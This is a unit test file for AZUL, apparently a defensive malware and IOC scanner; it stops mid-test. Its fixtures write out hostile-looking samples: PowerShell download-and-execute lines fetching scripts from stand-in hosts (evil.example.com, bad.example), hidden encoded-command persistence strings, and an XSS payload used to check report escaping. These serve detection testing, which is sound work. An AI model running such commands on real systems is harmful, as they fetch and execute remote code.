"""Offline unit tests for AZUL (no network, no API key needed)."""
import hashlib
import json
import os
import sys
import tempfile
import time
import unittest
from unittest.mock import patch
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from azul.config import mask_key, resolve_api_key
from azul.feed import import_iocs_json
from azul.models import IOCRecord
from azul.monitor import Monitor
from azul.report import build_report, render_html, render_text
from azul.scanner import Scanner, hash_file, quarantine_file, restore_quarantined
from azul.severity import classify
from azul.store import IOCStore


class TestHashing(unittest.TestCase):
    def test_known_vectors(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "hello.txt"
            p.write_bytes(b"hello world")
            h = hash_file(p)
            self.assertEqual(h["md5"], "5eb63bbbe01eeed093cb22bb8f5acdc3")  # md5("hello world")
            self.assertEqual(h["sha1"], "2aae6c35c94fcfb415dbe95f408b9ce91ee846ed")  # sha1("hello world")
            self.assertEqual(h["sha256"], hashlib.sha256(b"hello world").hexdigest())


class TestStoreAndScanner(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.store = IOCStore(Path(self.tmp.name) / "t.db")
        self.dir = Path(self.tmp.name) / "scan"
        self.dir.mkdir()

    def tearDown(self):
        self.store.close()
        self.tmp.cleanup()

    def _plant(self, name="evil.exe", content=b"MZ-fake-malware"):
        p = self.dir / name
        p.write_bytes(content)
        return p, hash_file(p)

    def test_hash_match_detected_high(self):
        p, h = self._plant()
        self.store.upsert_iocs([IOCRecord(
            source="malwarebazaar", value=h["sha256"], ioc_type="sha256_hash",
            malware="TestFamily", malware_printable="TestFamily",
            threat_type="malware_sample", confidence=85)])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False, use_cache=False)
        self.assertEqual(res.files_scanned, 1)
        self.assertEqual(len(res.threats), 1)
        t = res.threats[0]
        self.assertEqual(t.kind, "file_hash")
        self.assertEqual(t.malware, "TestFamily")
        self.assertGreaterEqual(t.score, 70)
        self.assertEqual(t.severity, "high")
        self.assertTrue(t.remediation)

    def test_clean_file_no_threat_and_cache(self):
        p, _h = self._plant("good.txt", b"hello")
        sc = Scanner(self.store)
        r1 = sc.scan_paths([self.dir], scan_processes_flag=False, scan_network_flag=False)
        r2 = sc.scan_paths([self.dir], scan_processes_flag=False, scan_network_flag=False)
        self.assertEqual(r1.threats, [])
        self.assertEqual(r1.files_scanned, 1)
        self.assertEqual(r2.files_cached, 1)  # second pass served from hash cache

    def test_false_positive_downgraded_not_hidden(self):
        p, h = self._plant()
        self.store.upsert_iocs([IOCRecord(
            source="threatfox", value=h["sha256"], ioc_type="sha256_hash",
            malware="win.fake", malware_printable="Fake", confidence=100)])
        self.store.replace_fplist([("sha256_hash", h["sha256"])])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False, use_cache=False)
        self.assertEqual(len(res.threats), 1)
        self.assertEqual(res.threats[0].severity, "low")
        self.assertTrue(any("False Positive" in n for n in res.threats[0].notes))

    def test_ip_and_domain_matching(self):
        self.store.upsert_iocs([
            IOCRecord(source="threatfox", value="203.0.113.7:8443", ioc_type="ip:port",
                      malware="win.x", malware_printable="X", threat_type="botnet_cc", confidence=75),
            IOCRecord(source="threatfox", value="evil.example.com", ioc_type="domain",
                      malware="win.y", malware_printable="Y", threat_type="payload_delivery", confidence=75),
        ])
        self.assertTrue(self.store.match_ip("203.0.113.7", 8443))
        # bare-IP lookup must NOT match an ip:port IoC (different port != same C2)
        self.assertFalse(self.store.match_ip("203.0.113.7"))
        self.store.upsert_iocs([IOCRecord(source="threatfox", value="203.0.113.8", ioc_type="ip",
                                          malware="win.w", confidence=60)])
        self.assertTrue(self.store.match_ip("203.0.113.8", 443))  # plain ip matches any port
        self.assertTrue(self.store.match_domain("www.evil.example.com"))  # parent match
        self.assertFalse(self.store.match_domain("good.example.org"))

    def test_content_scan_finds_domain_ioc(self):
        script = self.dir / "run.txt"  # .txt avoids host AV flagging a .ps1 in temp during tests
        script.write_text('Invoke-WebRequest http://cdn.evil.example.com/payload.ps1\r\n')
        self.store.upsert_iocs([IOCRecord(
            source="threatfox", value="cdn.evil.example.com", ioc_type="domain",
            malware="win.z", malware_printable="Z", confidence=80)])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False,
            content_scan=True, use_cache=False)
        self.assertTrue(any(t.kind == "content_indicator" for t in res.threats))

    def test_quarantine_roundtrip(self):
        p, h = self._plant("bad.bin", b"bad-bytes")
        qdir = Path(self.tmp.name) / "quarantine"
        meta = quarantine_file(p, qdir)
        self.assertFalse(p.exists())
        self.assertEqual(meta["sha256"], h["sha256"])
        restored = restore_quarantined(meta["quarantined_path"])
        self.assertEqual(Path(restored).read_bytes(), b"bad-bytes")

    def test_import_json_and_stats(self):
        f = Path(self.tmp.name) / "feed.json"
        f.write_text(json.dumps({"data": [{
            "id": "1", "ioc": "198.51.100.9", "ioc_type": "ip", "malware": "win.imp",
            "malware_printable": "Imported", "threat_type": "botnet_cc",
            "confidence_level": 60, "first_seen": "2026-01-01 00:00:00 UTC"}]}))
        out = import_iocs_json(f, self.store)
        self.assertEqual(out["imported"], 1)
        self.assertTrue(self.store.match_ip("198.51.100.9"))
        self.assertEqual(self.store.stats()["total_iocs"], 1)

    def test_report_renders_and_escapes(self):
        p, h = self._plant()
        self.store.replace_fplist([])
        self.store.upsert_iocs([IOCRecord(
            source="test", value=h["md5"], ioc_type="md5",
            malware='<script>alert(1)</script>', malware_printable="<b>X</b>", confidence=90)])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False, use_cache=False)
        report = build_report(res, self.store.stats())
        txt = render_text(report)
        self.assertIn("files scanned (hashed)", txt.lower().replace("files scanned", "files scanned"))
        htm = render_html(report)
        self.assertNotIn("<script>alert(1)</script>", htm)
        self.assertNotIn("<b>X</b>", htm)
        self.assertIn("&lt;b&gt;", htm)  # printable family name is HTML-escaped
        self.assertIn("Security suggestions", htm)


class TestMonitor(unittest.TestCase):
    def test_poll_detects_new_file(self):
        with tempfile.TemporaryDirectory() as d:
            base = Path(d)
            watch = base / "watch"
            watch.mkdir()
            store = IOCStore(base / "m.db")
            # pre-plant a file whose hash is a known IOC, but add it AFTER
            # the baseline snapshot so the poll must catch it as "new"
            target = watch / "dropped.bin"
            content = b"dropped-payload"
            sha = hashlib.sha256(content).hexdigest()
            store.upsert_iocs([IOCRecord(source="test", value=sha, ioc_type="sha256",
                                         malware="win.drop", confidence=90)])
            mon = Monitor([watch], store)
            self.assertEqual(mon.poll_once(), [])  # baseline (empty dir)
            target.write_bytes(content)
            threats = mon.poll_once()
            self.assertEqual(len(threats), 1)
            self.assertEqual(threats[0].path, str(target))
            store.close()


class TestAbuseChParsing(unittest.TestCase):
    def test_no_result_string_payload_is_sanitised(self):
        # ThreatFox replies {"query_status": "no_result", "data": "Your search..."} (data is a str!)
        from azul.abusech import AbuseChClient
        out = AbuseChClient._check(
            {"query_status": "no_result", "data": "Your search did not yield any results"},
            "ThreatFox search_hash", allow_no_results=True)
        self.assertEqual(out["data"], [])
        # MalwareBazaar unknown hash
        out2 = AbuseChClient._check({"query_status": "hash_not_found"}, "MB", allow_no_results=True)
        self.assertEqual(out2["data"], [])


class TestSeverityAndConfig(unittest.TestCase):
    def test_severity_label_emoji(self):
        from azul.severity import severity_label
        self.assertEqual(severity_label("high"), "🔴 HIGH")
        self.assertEqual(severity_label("medium"), "🟡 MEDIUM")
        self.assertEqual(severity_label("low"), "🟢 LOW")
        self.assertEqual(severity_label("HIGH"), "🔴 HIGH")
        self.assertTrue(severity_label("bogus").startswith("⚪"))
        self.assertEqual(severity_label("high", heuristic=True), "🟠 HIGH")
        self.assertEqual(severity_label("low", heuristic=True), "🟠 LOW")
        from azul.models import Threat
        from azul.severity import threat_severity_label
        t = Threat(kind="yara_match", severity="medium", score=60, title="x",
                   indicator="y", source="heuristic")
        self.assertEqual(threat_severity_label(t), "🟠 MEDIUM")
    def test_classify_bands(self):
        sev, score, impact, rem, notes = classify(
            kind="content_indicator", ioc_type="domain", threat_type="payload_delivery",
            malware="Unknown", confidence=50)
        self.assertIn(sev, ("low", "medium"))
        self.assertTrue(impact)
        sev2, score2, *_ = classify(
            kind="file_hash", ioc_type="sha256", threat_type="malware_sample",
            malware="RansomwareFamily", confidence=100)
        self.assertEqual(sev2, "high")
        self.assertGreater(score2, score)

    def test_env_key_resolution_and_masking(self):
        old = os.environ.get("ABUSECH_API_KEY")
        os.environ["ABUSECH_API_KEY"] = "abcd1234secretkey"
        try:
            self.assertEqual(resolve_api_key(), "abcd1234secretkey")
            self.assertEqual(resolve_api_key("explicit"), "explicit")
        finally:
            if old is None:
                os.environ.pop("ABUSECH_API_KEY", None)
            else:
                os.environ["ABUSECH_API_KEY"] = old
        self.assertNotIn("secret", mask_key("abcd1234secretkey"))


class TestHeuristicsPure(unittest.TestCase):
    def test_extract_target(self):
        from azul.heuristics import extract_target
        self.assertEqual(extract_target(r'"C:\Program Files\App\app.exe" --flag')[0],
                         r"C:\Program Files\App\app.exe")
        self.assertEqual(extract_target(r"C:\Users\x\AppData\Local\evil.exe -hidden")[0],
                         r"C:\Users\x\AppData\Local\evil.exe")
        self.assertEqual(extract_target("powershell.exe -enc AAA==")[0], "powershell.exe")
        self.assertEqual(extract_target("")[0], "")

    def test_user_writable_detection(self):
        from azul.heuristics import is_user_writable_path
        self.assertTrue(is_user_writable_path(r"C:\Users\bob\AppData\Roaming\evil.exe", r"C:\Users\bob"))
        self.assertTrue(is_user_writable_path(r"C:\Users\bob\Downloads\tool.exe", r"C:\Users\bob"))
        self.assertFalse(is_user_writable_path(r"C:\Windows\System32\svchost.exe", r"C:\Users\bob"))
        self.assertFalse(is_user_writable_path(r"C:\Program Files\App\app.exe", r"C:\Users\bob"))
        self.assertTrue(is_user_writable_path("/home/bob/Downloads/x", "/home/bob"))

    def test_unsigned_assessment(self):
        from azul.heuristics import unsigned_assessment
        self.assertIsNone(unsigned_assessment(r"C:\Users\bob\Downloads\a.exe", "Valid"))
        self.assertIsNone(unsigned_assessment(r"C:\Users\bob\Downloads\a.exe", None))
        sev, _score, _n = unsigned_assessment(r"C:\Users\bob\Downloads\a.exe", "NotSigned")
        self.assertEqual(sev, "low")
        sev2, _s2, notes2 = unsigned_assessment(r"C:\Users\bob\AppData\svchost.exe", "NotSigned")
        self.assertEqual(sev2, "medium")  # masquerade name escalates
        self.assertTrue(any("masquerad" in n for n in notes2))
        sev3, _s3, _n3 = unsigned_assessment(r"C:\Users\bob\Downloads\a.exe", "HashMismatch")
        self.assertEqual(sev3, "medium")

    def test_script_abuse_reasons(self):
        from azul.heuristics import script_abuse_reasons
        reasons = script_abuse_reasons("powershell.exe", "powershell -WindowStyle Hidden -EncodedCommand AAA")
        self.assertTrue(reasons)
        self.assertEqual(script_abuse_reasons("notepad.exe", "notepad x.txt"), [])


class TestPersistenceScan(unittest.TestCase):
    def setUp(self):
        try:
            self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        except TypeError:
            self.tmp = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp.name)
        self.store = IOCStore(self.base / "t.db")
        self.scanner = Scanner(self.store)
        self.scanner.heuristics = True

    def tearDown(self):
        self.store.close()
        self.tmp.cleanup()

    def test_ioc_target_is_high(self):
        from azul.persistence import PersistenceEntry
        target = self.base / "evil.exe"
        target.write_bytes(b"MZ-persistence-payload")
        h = hash_file(target)
        self.store.upsert_iocs([IOCRecord(source="test", value=h["sha256"], ioc_type="sha256",
                                          malware="win.persist", confidence=95)])
        entry = PersistenceEntry("registry_run", "EvilRun", f'"{target}"', "HKCU Run")
        threats, scanned = self.scanner.scan_persistence(entries=[entry])
        self.assertEqual(scanned, 1)
        self.assertEqual(len(threats), 1)
        self.assertEqual(threats[0].kind, "persistence_hash")
        self.assertEqual(threats[0].severity, "high")

    def test_abused_interpreter_in_user_path_is_medium_heuristic(self):
        from azul.persistence import PersistenceEntry
        (self.base / "AppData").mkdir()
        fake_ps = self.base / "AppData" / "powershell.exe"
        fake_ps.write_bytes(b"not really powershell")
        entry = PersistenceEntry("scheduled_task", "Upd",
                                 f'powershell.exe -WindowStyle Hidden -EncodedCommand AAA '
                                 f'# target under {self.base / "AppData"}',
                                 "Task Scheduler")
        # extract_target gives powershell.exe (bare name) — user-writable via AppData in command/location:
        # simulate by pointing command at the fake binary path instead
        entry = PersistenceEntry("scheduled_task", "Upd",
                                 f'"{fake_ps}" -WindowStyle Hidden -EncodedCommand AAA',
                                 "Task Scheduler")
        threats, _ = self.scanner.scan_persistence(entries=[entry])
        self.assertEqual(len(threats), 1)
        self.assertEqual(threats[0].kind, "persistence")
        self.assertIn("heuristic", threats[0].title.lower())

    def test_benign_system_entry_not_flagged(self):
        from azul.persistence import PersistenceEntry
        entry = PersistenceEntry("service", "DiagTrack",
                                 r'"C:\Windows\System32\svchost.exe" -k netsvcs', "Service")
        threats, _ = self.scanner.scan_persistence(entries=[entry])
        self.assertEqual(threats, [])

    def test_unsigned_persistence_entry(self):
        from unittest.mock import patch
        from azul.persistence import PersistenceEntry
        home_fake = self.base / "Downloads"
        home_fake.mkdir()
        target = home_fake / "updater.exe"
        target.write_bytes(b"MZ-unsigned-updater")
        entry = PersistenceEntry("registry_run", "Updater", f'"{target}"', "HKCU Run")
        with patch("azul.scanner.authenticode_statuses",
                   return_value={str(target): "NotSigned"}):
            with patch.object(Path, "home", return_value=self.base):
                threats, _ = self.scanner.scan_persistence(entries=[entry])
        self.assertEqual(len(threats), 1)
        self.assertIn("Unsigned persistence", threats[0].title)


class TestEngines(unittest.TestCase):
    def test_clamav_parse(self):
        from azul.engines import parse_clamscan_output
        out = ("C:\\Users\\bob\\Downloads\\a.exe: Win.Trojan.Agent-12345 FOUND\n"
               "C:\\Users\\bob\\Downloads\\b.txt: OK\n----------- SCAN SUMMARY -----------")
        hits = parse_clamscan_output(out)
        self.assertEqual(hits, [(r"C:\Users\bob\Downloads\a.exe", "Win.Trojan.Agent-12345")])

    def test_yara_shipped_rules_match_sample(self):
        try:
            import yara  # noqa: F401
        except Exception:
            self.skipTest("yara-python not installed")
        from azul import engines
        rules_dir = Path(__file__).resolve().parents[1] / "azul" / "rules"
        try:
            ctx = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        except TypeError:
            ctx = tempfile.TemporaryDirectory()
        with ctx as d:
            store = IOCStore(Path(d) / "t.db")
            scanner = Scanner(store)
            scanner.yara_dirs = [str(rules_dir)]
            sample = Path(d) / "dl.txt"  # .txt: host AV locks malicious-looking .ps1 files in temp
            sample.write_text(
                "powershell -WindowStyle Hidden Invoke-Expression "
                "(New-Object Net.WebClient).DownloadString('http://bad.example/x.ps1')\n")
            threats = scanner.yara_threats_for(sample)
            store.close()
        self.assertTrue(any(t.kind == "yara_match" for t in threats), threats)
        self.assertTrue(any("AZUL_PowerShell_Download_Exec" in t.malware for t in threats))


class TestHistoryStore(unittest.TestCase):
    def test_record_and_alert_dedup(self):
        from azul.models import ScanResult, Threat, utcnow_iso
        try:
            ctx = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        except TypeError:
            ctx = tempfile.TemporaryDirectory()
        with ctx as d:
            store = IOCStore(Path(d) / "h.db")
            res = ScanResult(started_at="2026-01-01T00:00:00Z", finished_at="2026-01-01T00:01:00Z",
                             files_scanned=3, roots=["/tmp/x"],
                             threats=[Threat(kind="file_hash", severity="high", score=90,
                                             title="t", indicator="/tmp/x/evil.exe",
                                             malware="Fam", path="/tmp/x/evil.exe")])
            sid = store.record_scan(res, source="test")
            self.assertGreaterEqual(sid, 1)
            self.assertEqual(store.list_scans(5)[0]["threats_total"], 1)
            stats = store.detection_stats()
            self.assertEqual(stats["total_detections"], 1)
            self.assertEqual(stats["top_malware_detected"][0]["name"], "Fam")
            alert = Threat(kind="file_hash", severity="high", score=90, title="t",
                           indicator="/tmp/x/other.exe", malware="Fam", path="/tmp/x/other.exe",
                           detected_at=utcnow_iso())
            self.assertTrue(store.record_alert(alert))
            self.assertFalse(store.record_alert(alert))  # dedup window
            counts = store.clear_history()
            self.assertEqual(counts["scans"], 1)
            self.assertEqual(counts["detections"], 2)  # 1 from scan + 1 alert
            self.assertEqual(store.detection_stats()["total_detections"], 0)
            self.assertEqual(store.list_scans(), [])
            self.assertEqual(store.recent_detections(), [])
            store.close()


class TestParallelAndResponses(unittest.TestCase):
    def test_parallel_scan_matches_sequential(self):
        with tempfile.TemporaryDirectory() as d:
            base = Path(d)
            scan = base / "s"; scan.mkdir()
            evil = scan / "e.bin"; evil.write_bytes(b"evil-parallel")
            (scan / "g.txt").write_text("good")
            store = IOCStore(base / "p.db")
            h = hashlib.sha256(b"evil-parallel").hexdigest()
            store.upsert_iocs([IOCRecord(source="t", value=h, ioc_type="sha256",
                                         malware="ParFam", confidence=90)])
            res = Scanner(store).scan_paths([scan], scan_processes_flag=False,
                                            scan_network_flag=False, use_cache=False, workers=2)
            self.assertEqual(len(res.threats), 1)
            self.assertEqual(res.files_scanned, 2)
            store.close()

    def test_terminate_spawned_process(self):
        import subprocess as _sp
        from azul.scanner import terminate_process
        proc = _sp.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        try:
            ok, msg = terminate_process(proc.pid)
            self.assertTrue(ok, msg)
            proc.wait(timeout=10)
            self.assertIsNotNone(proc.poll())
        finally:
            if proc.poll() is None:
                proc.kill()

    def test_quarantine_listing(self):
        from azul.scanner import list_quarantine_entries
        with tempfile.TemporaryDirectory() as d:
            base = Path(d)
            f = base / "bad.bin"; f.write_bytes(b"x")
            meta = quarantine_file(f, base / "q")
            entries = list_quarantine_entries(base / "q")
            self.assertEqual(len(entries), 1)
            self.assertEqual(entries[0]["original_path"], meta["original_path"])
            self.assertTrue(entries[0]["exists"])


class TestWatcher(unittest.TestCase):
    def test_diff_snapshots_pure(self):
        from azul.watcher import diff_snapshots
        old = {"a": (1, 1), "b": (2, 2), "c": (3, 3)}
        new = {"a": (1, 1), "b": (9, 9), "d": (4, 4)}
        changed, removed = diff_snapshots(old, new)
        self.assertEqual(sorted(changed), ["b", "d"])
        self.assertEqual(removed, ["c"])

    def test_realtime_watcher_detects_write(self):
        import threading as _th
        if not sys.platform.startswith(("win", "linux")):
            self.skipTest("realtime backend only on Windows/Linux")
        from azul.watcher import make_watcher
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            seen: list = []
            ev = _th.Event()

            def cb(paths):
                seen.extend(paths)
                ev.set()

            w = make_watcher([d], cb, debounce=0.5)
            if not w.start():
                self.skipTest("watcher backend unavailable on this host")
            try:
                time.sleep(0.3)
                Path(d, "rt.bin").write_bytes(b"realtime payload")
                self.assertTrue(ev.wait(timeout=15), f"no realtime event; got {seen}")
                self.assertTrue(any("rt.bin" in p for p in seen), seen)
            finally:
                w.stop(timeout=3)


class TestPeImphash(unittest.TestCase):
    def test_non_pe_returns_none(self):
        from azul.peimports import imphash_from_bytes
        self.assertIsNone(imphash_from_bytes(b"hello world, not a PE"))
        self.assertIsNone(imphash_from_bytes(b"MZ" + b"\x00" * 128))

    def test_matches_pefile_when_available(self):
        try:
            import pefile
        except Exception:
            self.skipTest("pefile not installed (fuzzy extra)")
        host = Path(r"C:\Windows\System32\hostname.exe")
        if not host.exists():
            self.skipTest("hostname.exe not present (Windows test fixture)")
        from azul.peimports import compute_imphash, imphash_from_bytes
        expected = pefile.PE(str(host)).get_imphash()
        self.assertEqual(compute_imphash(host), expected)
        self.assertEqual(imphash_from_bytes(host.read_bytes()), expected)


class _FakeDeepClient:
    def __init__(self, exact=None, imphash_hits=None):
        self.exact = exact or []
        self.imphash_hits = imphash_hits or []
        self.imphash_calls = 0

    def malwarebazaar_get_info(self, h):
        return self.exact

    def threatfox_search_hash(self, h):
        return []

    def urlhaus_payload(self, h):
        return []

    def malwarebazaar_get_imphash(self, imp, limit=10):
        self.imphash_calls += 1
        return self.imphash_hits

    def malwarebazaar_get_tlsh(self, t, limit=10):
        return []


class TestDeepCheck(unittest.TestCase):
    def _setup(self, d):
        base = Path(d)
        store = IOCStore(base / "deep.db")
        f = base / "sample.bin"
        f.write_bytes(b"deep-check-sample-bytes")
        return store, Scanner(store), f

    def test_exact_hit_and_cache(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            store, scanner, f = self._setup(d)
            hashes = hash_file(f)
            rec = IOCRecord(source="malwarebazaar", value=hashes["sha256"], ioc_type="sha256",
                            malware="FakeFam", malware_printable="FakeFam",
                            threat_type="malware_sample", confidence=85)
            threats = scanner.deep_check_file(f, hashes, client=_FakeDeepClient(exact=[rec]))
            self.assertEqual(len(threats), 1)
            self.assertEqual(threats[0].kind, "deep_online")
            self.assertEqual(threats[0].malware, "FakeFam")

            class Exploding:
                def __getattr__(self, name):
                    raise AssertionError(f"cache miss: called {name}")
            cached = scanner.deep_check_file(f, hashes, client=Exploding())
            self.assertEqual(len(cached), 1)
            store.close()

    def test_no_hit_cached_empty(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            store, scanner, f = self._setup(d)
            hashes = hash_file(f)
            threats = scanner.deep_check_file(f, hashes, client=_FakeDeepClient())
            self.assertEqual(threats, [])

            class Exploding:
                def __getattr__(self, name):
                    raise AssertionError(f"cache miss: called {name}")
            self.assertEqual(scanner.deep_check_file(f, hashes, client=Exploding()), [])
            store.close()

    def test_fuzzy_imphash_hit_and_signed_skip(self):
        from unittest.mock import patch
        host = Path(r"C:\Windows\System32\hostname.exe")
        if not host.exists():
            self.skipTest("hostname.exe fixture missing")
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            store = IOCStore(base / "deep.db")
            scanner = Scanner(store)
            local = base / "prog.exe"
            local.write_bytes(host.read_bytes())
            hashes = hash_file(local)
            hit = [{"sha256_hash": "f" * 64, "signature": "SomeFam", "file_name": "x.exe"}]
            fake = _FakeDeepClient(imphash_hits=hit)
            with patch("azul.scanner.authenticode_statuses", return_value={}):
                threats = scanner.deep_check_file(local, hashes, client=fake)
            self.assertTrue(any(t.kind == "fuzzy_match" for t in threats), threats)
            self.assertEqual(fake.imphash_calls, 1)
            # validly signed: fuzzy must be skipped entirely
            fake2 = _FakeDeepClient(imphash_hits=hit)
            with patch("azul.scanner.authenticode_statuses",
                       return_value={str(local): "Valid"}):
                threats2 = scanner.deep_check_file(local, hashes, client=fake2, force=True)
            self.assertEqual(threats2, [])
            self.assertEqual(fake2.imphash_calls, 0)
            store.close()


class TestDaemonAndTrayGuards(unittest.TestCase):
    def test_pidfile_roundtrip(self):
        from azul import daemon as _d
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            self.assertIsNone(_d.read_pid(Path(d)))
            _d.write_pid(4242, Path(d))
            self.assertEqual(_d.read_pid(Path(d)), 4242)
            self.assertTrue(_d.pid_alive(os.getpid()))
            self.assertFalse(_d.pid_alive(0))
            _d.clear_pid(Path(d))
            self.assertIsNone(_d.read_pid(Path(d)))

    def test_logo_loading(self):
        try:
            import PIL  # noqa: F401
        except Exception:
            self.skipTest("Pillow not installed")
        from azul.tray import load_logo_image, make_icon_image
        img = load_logo_image(64)
        self.assertIsNotNone(img, "repo-root icon.png should load")
        self.assertLessEqual(max(img.size), 64)
        canvas = make_icon_image(64)
        self.assertEqual(canvas.size, (64, 64))

    def test_tray_icon_image_and_app(self):
        try:
            import pystray  # noqa: F401
            from PIL import Image  # noqa: F401
        except Exception:
            self.skipTest("pystray/Pillow not installed (tray extra)")
        from azul.tray import TrayApp, make_icon_image
        img = make_icon_image(64)
        self.assertEqual(img.size, (64, 64))
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            try:
                app = TrayApp(data_dir=Path(d))
            except Exception as e:
                self.skipTest(f"tray app construction unavailable here: {e}")
            try:
                self.assertIsNotNone(app.icon)
            finally:
                app.store.close()

    def test_service_guard_without_pywin32(self):
        from azul import service as _svc
        if _svc.SERVICE_AVAILABLE:
            self.skipTest("pywin32 present — guard path not applicable")
        self.assertEqual(_svc.main(["azul-service", "status"]), 1)


class TestRuntimeDispatch(unittest.TestCase):
    def test_wants_cli(self):
        from azul.runtime import wants_cli
        self.assertFalse(wants_cli([]))
        self.assertFalse(wants_cli(["gui"]))
        self.assertFalse(wants_cli(["--background"]))
        self.assertFalse(wants_cli(["--data-dir", "D:\\x", "gui"]))
        self.assertFalse(wants_cli(["--background", "--data-dir", "D:\\x", "gui"]))
        self.assertTrue(wants_cli(["scan", "C:\\x"]))
        self.assertTrue(wants_cli(["--version"]))
        self.assertTrue(wants_cli(["--help"]))
        self.assertTrue(wants_cli(["monitor"]))
        self.assertTrue(wants_cli(["--data-dir", "D:\\x", "feed"]))
        self.assertTrue(wants_cli(["--background", "--data-dir", "D:\\x", "monitor"]))

    def test_self_command_unfrozen(self):
        from azul.runtime import self_command
        cmd = self_command("gui")
        self.assertEqual(cmd[0], sys.executable)
        self.assertIn("-m", cmd)


class TestNotifier(unittest.TestCase):
    def test_fake_tray_icon_receives_notification(self):
        from azul.notify import Notifier

        class FakeIcon:
            def __init__(self):
                self.calls = []

            def notify(self, message, title=None):
                self.calls.append((title, message))

        fake = FakeIcon()
        n = Notifier(icon=fake)
        self.assertTrue(n.notify("Title", "Body", "high"))
        self.assertEqual(fake.calls, [("Title", "Body")])
        self.assertEqual(n.backend, "tray")

    def test_no_backend_returns_false(self):
        from azul.notify import Notifier
        n = Notifier()
        n._tried_icon = True  # skip icon creation attempt
        n._burnttoast_ok = False
        with patch.object(sys, "platform", "win32"):
            self.assertFalse(n.notify("T", "M"))


class TestGuiBackground(unittest.TestCase):
    def _make_app(self):
        import tkinter as tk
        from azul.ui import AzulApp
        root = tk.Tk()
        root.withdraw()
        tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        app = AzulApp(root, data_dir=Path(tmp.name))
        return root, app, tmp

    def test_close_to_tray_then_final_close(self):
        from unittest.mock import patch
        try:
            root, app, tmp = self._make_app()
        except Exception as e:
            self.skipTest(f"no Tk display available: {e}")
        try:
            app.opt_background.set(True)
            with patch.object(app, "_start_tray_icon", return_value=True):
                app._on_close()
            self.assertEqual(root.state(), "withdrawn")
            app._final_close()
        finally:
            tmp.cleanup()

    def test_quarantine_aborts_when_file_changed_since_scan(self):
        try:
            root, app, tmp = self._make_app()
        except Exception as e:
            self.skipTest(f"no Tk display available: {e}")
        try:
            from azul.models import Threat as _Threat
            from azul.scanner import hash_file as _hf
            f = Path(tmp.name) / "victim.txt"
            f.write_text("revision-one")
            t = _Threat(kind="file_hash", severity="high", score=90, title="x",
                        indicator=str(f), path=str(f), hashes=_hf(f), source="test")
            app._add_threat_row(t)
            app.tree.selection_set("0")
            f.write_text("revision-two-changed-since-scan")
            with patch("azul.ui.messagebox.askyesno", return_value=True), \
                    patch("azul.ui.messagebox.showerror") as err:
                app._on_quarantine()
            err.assert_called_once()
            self.assertTrue(f.exists())
            self.assertEqual(f.read_text(), "revision-two-changed-since-scan")
            self.assertEqual(list((app.data_dir / "quarantine").glob("*")) if (app.data_dir / "quarantine").exists() else [], [])
        finally:
            app._final_close()
            tmp.cleanup()

    def test_tray_unavailable_confirm_dialog(self):
        import types
        from unittest.mock import patch
        try:
            root, app, tmp = self._make_app()
        except Exception as e:
            self.skipTest(f"no Tk display available: {e}")
        try:
            app.opt_background.set(True)
            app.monitor = types.SimpleNamespace(running=True, stop=lambda timeout=5: None)
            with patch.object(app, "_start_tray_icon", return_value=False), \
                    patch("azul.ui.messagebox.askyesno", return_value=False):
                app._on_close()
            self.assertTrue(root.winfo_exists())  # user said No: still open
            with patch.object(app, "_start_tray_icon", return_value=False), \
                    patch("azul.ui.messagebox.askyesno", return_value=True):
                app._on_close()
            try:
                alive = bool(root.winfo_exists())
            except Exception:
                alive = False
            self.assertFalse(alive)
        finally:
            tmp.cleanup()


class TestUpdater(unittest.TestCase):
    def test_parse_and_compare_versions(self):
        from azul.updater import is_newer, parse_version
        self.assertEqual(parse_version("v1.2.3"), (1, 2, 3))
        self.assertEqual(parse_version("1.2"), (1, 2))
        self.assertIsNone(parse_version("banana"))
        self.assertIsNone(parse_version(""))
        self.assertTrue(is_newer(parse_version("v1.10.0"), parse_version("1.9.9")))
        self.assertFalse(is_newer(parse_version("v1.1.4"), parse_version("1.1.4")))
        self.assertFalse(is_newer(parse_version("v1.0.0"), parse_version("1.1.4")))

    def _release(self, tag):
        return {"tag_name": tag, "name": tag, "html_url": "https://example.invalid/r",
                "assets": [{"name": "AZUL.exe", "browser_download_url": "https://example.invalid/AZUL.exe", "size": 100},
                           {"name": "AZUL-Setup.exe", "browser_download_url": "https://example.invalid/AZUL-Setup.exe", "size": 200},
                           {"name": "SHA256SUMS.txt", "browser_download_url": "https://example.invalid/SHA256SUMS.txt", "size": 10}]}

    def test_check_cache_and_skip(self):
        from azul import updater
        calls = {"n": 0}

        def fake_fetch(etag=None):
            calls["n"] += 1
            return self._release("v9.9.9"), 'W/"abc"'

        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            info, latest, err = updater.check_for_update("1.0.0", Path(d), _fetch=fake_fetch)
            self.assertIsNone(err)
            self.assertEqual(info.version, "9.9.9")
            self.assertEqual(latest, "9.9.9")
            self.assertEqual(calls["n"], 1)
            # cached within interval: no second fetch
            info2, _l, _e = updater.check_for_update("1.0.0", Path(d), _fetch=fake_fetch)
            self.assertEqual(calls["n"], 1)
            self.assertEqual(info2.version, "9.9.9")
            # skip this version -> suppressed even on fresh check
            updater.skip_version(Path(d), "9.9.9")
            info3, latest3, _ = updater.check_for_update("1.0.0", Path(d), force=True, _fetch=fake_fetch)
